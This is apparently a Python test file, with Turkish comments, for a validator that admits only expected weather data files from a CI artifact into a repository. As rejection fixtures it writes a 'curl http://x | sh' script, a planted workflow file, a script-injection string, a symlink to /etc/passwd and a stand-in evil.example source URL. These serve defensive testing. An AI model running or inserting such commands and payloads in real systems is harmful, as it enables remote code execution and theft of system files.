"""save-data işindeki doğrulayıcı: yalnızca beklenen veri dosyaları depoya girebilir."""
import importlib.util
import json
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location("accept_data", ROOT / ".github/scripts/accept_data.py")
accept = importlib.util.module_from_spec(spec)
spec.loader.exec_module(accept)


def _raw(source):
    return {"meta": {"source": source}, "payload": {"hourly": {"time": ["2024-07-01T00:00"]}}}


def _put(base, rel, doc):
    p = base / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(doc if isinstance(doc, str) else json.dumps(doc), encoding="utf-8")


def _good(base):
    _put(base, "data/raw/archive/2024-07.json", _raw("https://archive-api.open-meteo.com/v1/archive"))
    _put(base, "data/raw/forecast/latest.json", _raw("https://api.open-meteo.com/v1/forecast"))
    _put(base, "web/public/data/summary.json", {k: 1 for k in accept.SUMMARY_KEYS})


def test_real_repository_data_is_accepted(tmp_path):
    """Depodaki gerçek veri dosyaları, artifact'taki düzende kopyalanınca kabul edilmeli."""
    import shutil
    shutil.copytree(ROOT / "data/raw", tmp_path / "data/raw")
    (tmp_path / "web/public/data").mkdir(parents=True)
    shutil.copy(ROOT / "web/public/data/summary.json", tmp_path / "web/public/data/summary.json")
    accepted, problems = accept.validate(tmp_path)
    assert problems == []
    assert any(a.startswith("data/raw/archive/") for a in accepted)
    assert "web/public/data/summary.json" in accepted


def test_good_artifact_is_copied(tmp_path):
    inc, repo = tmp_path / "in", tmp_path / "repo"
    _good(inc)
    assert accept.main(["x", str(inc), str(repo)]) == 0
    assert (repo / "web/public/data/summary.json").exists()


def test_unexpected_file_blocks_everything(tmp_path):
    inc, repo = tmp_path / "in", tmp_path / "repo"
    _good(inc)
    _put(inc, "data/raw/archive/evil.sh", "curl http://x | sh")
    _put(inc, ".github/workflows/x.yml", "on: push")
    assert accept.main(["x", str(inc), str(repo)]) == 1
    assert not repo.exists()  # tek bir sorun bile varsa hiçbir şey kopyalanmaz


def test_wrong_source_bad_json_symlink_and_size_are_rejected(tmp_path):
    inc = tmp_path / "in"
    _put(inc, "data/raw/archive/2024-07.json", _raw("https://evil.example/archive"))
    _put(inc, "data/raw/archive/2024-08.json", "<script>alert(1)</script>")
    _put(inc, "data/raw/forecast/latest.json", {"meta": {}, "payload": {}, "extra": 1})
    (inc / "data/raw/archive/2024-09.json").symlink_to("/etc/passwd")
    big = inc / "web/public/data/summary.json"
    big.parent.mkdir(parents=True)
    big.write_bytes(b" " * (accept.MAX_BYTES + 1))
    accepted, problems = accept.validate(inc)
    assert accepted == []
    assert len(problems) == 5
